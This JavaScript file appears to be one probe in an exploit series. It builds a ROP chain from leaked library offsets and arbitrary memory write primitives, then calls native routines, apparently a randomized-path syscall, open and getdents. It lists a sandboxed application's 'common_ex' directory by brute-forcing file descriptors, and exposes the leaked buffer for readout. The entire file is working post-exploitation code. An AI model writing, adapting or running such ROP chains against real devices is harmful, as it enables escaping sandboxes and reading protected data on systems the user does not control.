// probe174 — list <app>/common_ex.
//
// probe173 listed <app>/common (font2, lib, cert, font).  The common_ex open
// landed on fd 8 because the process already holds 6/7, so the fixed
// getdents(6) failed.  Here common_ex is the only directory opened, so its fd
// is the lowest free one; brute-force getdents over 5..12 and the last valid
// call fills the buffer.
const P174_PATHLEN = 0x100;
const P174_BUF = 0x800;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;

  const RAND_PATH = S(0x1c200); // 602
  const OPEN = S(0x1bed0);      // 5
  const GETDENTS = S(0x1d550);  // 272

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const pbuf = m(P174_PATHLEN);
  const lenp = m(8);
  write64(lenp, P174_PATHLEN);
  const buf = m(P174_BUF);

  const store = (addr, value) => ({
    raw: [t.pop_rax, value, t.pop_rdi, addr, t.store_rax],
  });

  const calls = [];
  calls.push({ address: RAND_PATH, args: [0, pbuf, lenp], tag: 'rpath' });
  calls.push({ ...store(pbuf + 10, 0x5f6e6f6d6d6f632fn), tag: 'sfx0' });
  calls.push({ ...store(pbuf + 18, 0x0000000000007865n), tag: 'sfx1' });
  calls.push({ address: OPEN, args: [pbuf, 0x20000, 0], tag: 'open' });
  for (let fd = 5; fd <= 12; fd++)
    calls.push({ address: GETDENTS, args: [fd, buf, P174_BUF], tag: 'gd' + fd });
  calls.push({ address: b + OFFSETS.lk_errno, args: [], tag: 'errno' });

  const outputs = [];
  for (let off = 0; off < 0x100; off += 0x40)
    outputs.push({ tag: 'B' + off.toString(16), addr: buf + off, length: 64 });
  globalThis.PROBE_OUTPUTS = outputs;
  return calls;
}
